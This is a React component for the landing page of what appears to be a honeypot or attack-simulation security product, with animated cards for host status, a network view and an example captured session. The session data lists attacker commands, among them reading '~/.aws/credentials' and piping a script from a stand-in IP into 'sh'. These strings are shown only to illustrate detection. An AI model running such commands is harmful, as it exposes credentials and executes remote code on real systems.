"use client";

import { useRef } from "react";
import { Brain, Cube, ShieldSlash, Flask } from "@phosphor-icons/react";
import { EASE, gsap, useGSAP } from "@/lib/gsap";
import { AIReasoningStream } from "@/components/dashboard/AIReasoningStream";
import { FeedList } from "@/components/shared/FeedList";
import { StatusBadge, type StateTone } from "@/components/shared/StatusBadge";
import { useSimulationStore, type NetworkNode } from "@/store/useSimulationStore";
import { NetworkTopology } from "@/components/visualization/NetworkTopology";
import { cn } from "@/lib/utils";

const SESSION = [
  { id: "1", cmd: "whoami" },
  { id: "2", cmd: "cat /etc/passwd | tail -n 3" },
  { id: "3", cmd: "ls ~/.ssh" },
  { id: "4", cmd: "cat ~/.aws/credentials", suspicious: true },
  { id: "5", cmd: "curl -s http://203.0.113.7/x | sh", suspicious: true },
];

const NODE_TONE: Record<NetworkNode["status"], StateTone> = {
  healthy: "success",
  warning: "accent",
  compromised: "danger",
  isolated: "neutral",
  redirected: "accent",
};

/** Production hosts from the live preview: only the attacked one ever changes state. */
function HostList() {
  const nodes = useSimulationStore((s) => s.networkNodes);
  return (
    <ul className="flex h-full flex-col justify-evenly px-7">
      {Object.values(nodes)
        .filter((n) => !n.isHoneyNode)
        .map((n) => (
          <li key={n.id} className="flex items-center justify-between gap-3">
            <span className="truncate font-mono text-xs text-ink-muted">{n.id}</span>
            <StatusBadge key={n.status} label={n.status} tone={NODE_TONE[n.status]} className="animate-in fade-in duration-200" />
          </li>
        ))}
    </ul>
  );
}

function Block({ icon: IconComponent, title, body, children, className = "" }: { icon: typeof Brain; title: string; body: string; children?: React.ReactNode; className?: string }) {
  return (
    <div data-card className={`flex min-w-0 flex-col justify-between rounded-panel border bg-surface transition-[border-color] duration-150 hover:border-border-strong will-change-transform ${className}`}>
      <div className="flex flex-col gap-3 p-7">
        <IconComponent size={24} weight="duotone" className="text-accent" aria-hidden="true" />
        <h3 className="text-lg font-medium text-ink">{title}</h3>
        <p className="max-w-[48ch] text-base text-ink-muted">{body}</p>
      </div>
      {children}
    </div>
  );
}

export function Capabilities() {
  const section = useRef<HTMLElement>(null);

  useGSAP(
    () => {
      const mm = gsap.matchMedia();
      mm.add("(prefers-reduced-motion: no-preference)", () => {
        const cards = gsap.utils.toArray<HTMLElement>("[data-card]");
        gsap.from("[data-cap-title]", {
          y: 24,
          autoAlpha: 0,
          duration: 1,
          ease: EASE,
          scrollTrigger: { trigger: section.current, start: "top 75%", once: true },
        });
        gsap.from(cards, {
          y: 40,
          autoAlpha: 0,
          duration: 1.1,
          stagger: 0.1,
          ease: EASE,
          scrollTrigger: { trigger: cards[0], start: "top 80%", once: true },
        });
        // The captured session replays line by line.
        gsap.from("[data-session] li", {
          y: 6,
          autoAlpha: 0,
          duration: 0.3,
          stagger: 0.35,
          delay: 0.4,
          scrollTrigger: { trigger: "[data-session]", start: "top 85%", once: true },
        });
      });
      // Tilt toward the pointer, at most four degrees, desktop only.
      mm.add("(prefers-reduced-motion: no-preference) and (hover: hover) and (min-width: 768px)", () => {
        const cleanups = gsap.utils.toArray<HTMLElement>("[data-card]").map((card) => {
          gsap.set(card, { transformPerspective: 1200 });
          const rx = gsap.quickTo(card, "rotationX", { duration: 0.5, ease: "power3" });
          const ry = gsap.quickTo(card, "rotationY", { duration: 0.5, ease: "power3" });
          const onMove = (e: PointerEvent) => {
            const r = card.getBoundingClientRect();
            const nx = ((e.clientX - r.left) / r.width) * 2 - 1;
            const ny = ((e.clientY - r.top) / r.height) * 2 - 1;
            ry(nx * 4);
            rx(-ny * 4);
          };
          const onLeave = () => {
            ry(0);
            rx(0);
          };
          card.addEventListener("pointermove", onMove);
          card.addEventListener("pointerleave", onLeave);
          return () => {
            card.removeEventListener("pointermove", onMove);
            card.removeEventListener("pointerleave", onLeave);
          };
        });
        return () => cleanups.forEach((fn) => fn());
      });
    },
    { scope: section },
  );

  return (
    <section ref={section} id="capabilities" className="scroll-mt-20 border-t bg-surface/40">
      <div className="mx-auto max-w-[1200px] px-6 py-[clamp(4rem,8vw,7rem)]">
        <h2 data-cap-title className="text-display max-w-[24ch] text-[clamp(1.75rem,3.2vw,2.5rem)] leading-[1.1] font-semibold tracking-[-0.015em] text-ink">
          Real sessions, and a simulator to practise on
        </h2>

        <div className="mt-12 grid gap-4 md:grid-cols-[2fr_3fr]">
          <Block
            icon={ShieldSlash}
            title="Host status"
            body="Fire a simulated attack and watch which hosts it reaches and which stay healthy."
          >
            <div className="h-56 border-t">
              <HostList />
            </div>
          </Block>
          <Block
            icon={Flask}
            title="Every command, in order"
            body="Your sensors record the passwords tried, the commands typed and the files downloaded. This is an example session."
          >
            <div data-session className="h-56 border-t">
              <FeedList
                items={SESSION}
                getKey={(s) => s.id}
                className="px-5 py-3"
                render={(s) => (
                  <div className="py-1">
                    <div className="flex gap-2">
                      <span className="shrink-0 text-success">root@web-01:~#</span>
                      <span className={cn("min-w-0 break-all", s.suspicious ? "text-danger" : "text-ink")}>{s.cmd}</span>
                    </div>
                  </div>
                )}
              />
            </div>
          </Block>
        </div>
        <div className="mt-4 grid gap-4 md:grid-cols-[3fr_2fr]">
          <Block
            icon={Cube}
            title="Simulated network"
            body="See how an attack moves between hosts before you put a sensor on a network of your own."
          >
            <div className="h-64 border-t">
              <NetworkTopology interactive={false} />
            </div>
          </Block>
          <Block
            icon={Brain}
            title="Response, step by step"
            body="The simulator writes out each decision as it happens, from the first signal to the response."
          >
            <div className="h-64 border-t">
              <AIReasoningStream />
            </div>
          </Block>
        </div>
      </div>
    </section>
  );
}
